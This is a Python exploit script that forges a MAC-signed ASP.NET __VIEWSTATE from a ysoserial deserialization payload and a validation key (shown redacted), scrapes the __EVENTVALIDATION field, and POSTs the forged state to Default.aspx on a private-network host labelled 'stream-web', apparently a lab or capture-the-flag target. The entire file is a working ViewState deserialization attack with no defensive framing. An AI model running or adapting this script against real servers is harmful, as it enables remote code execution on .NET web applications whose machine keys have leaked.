#!/usr/bin/env python3
"""Forge a signed ASP.NET __VIEWSTATE (ObjectStateFormatter/BinaryFormatter)
from a raw ysoserial payload and POST it to stream-web Default.aspx.
Usage: forge_viewstate.py <payload_file> [--dry]
"""
import base64, hashlib, hmac, re, sys, urllib.request, urllib.parse, urllib.error, time

VK = bytes.fromhex('[redacted]')
GEN = 0xCA0B0334
URL = 'http://192.168.140.10/Default.aspx'


def varint(n: int) -> bytes:
    out = b''
    while True:
        b = n & 0x7f
        n >>= 7
        if n:
            out += bytes([b | 0x80])
        else:
            out += bytes([b])
            return out


def build_viewstate(payload: bytes) -> str:
    # ysoserial LosFormatter output is base64 text that already starts with
    # the ObjectStateFormatter 0xff 0x01 0x32 wrapper; decode it if so.
    p = payload.strip()
    if p.startswith(b'/wE'):
        p = base64.b64decode(p)
    mac = hmac.new(VK, p + GEN.to_bytes(4, 'little'), hashlib.sha1).digest()
    return base64.b64encode(p + mac).decode()


def main() -> None:
    payload = open(sys.argv[1], 'rb').read()
    dry = '--dry' in sys.argv
    vs = build_viewstate(payload)
    html = urllib.request.urlopen(URL, timeout=15).read().decode('latin-1')
    m = re.search(r'name="__EVENTVALIDATION"[^>]*value="([^"]+)"', html)
    if not m:
        print('no __EVENTVALIDATION found')
        return
    ev = m.group(1)
    if dry:
        print('dry: vs len', len(vs), 'ev len', len(ev))
        return
    data = urllib.parse.urlencode({
        '__VIEWSTATE': vs,
        '__VIEWSTATEGENERATOR': '%08X' % GEN,
        '__EVENTVALIDATION': ev,
        'txtSearch': 'news',
        'btnSearch': 'Search',
    }).encode()
    req = urllib.request.Request(URL, data=data, headers={
        'Content-Type': 'application/x-www-form-urlencoded',
        'User-Agent': 'Mozilla/5.0',
    })
    t0 = time.time()
    try:
        r = urllib.request.urlopen(req, timeout=20)
        body = r.read(400).decode('latin-1', 'replace')
        print('HTTP', r.status, 'in %.1fs' % (time.time() - t0))
        print(body[:200])
    except urllib.error.HTTPError as e:
        print('HTTP', e.code, 'in %.1fs' % (time.time() - t0), e.read(200).decode('latin-1', 'replace'))
    except Exception as e:
        print('ERR after %.1fs:' % (time.time() - t0), e)


if __name__ == '__main__':
    main()
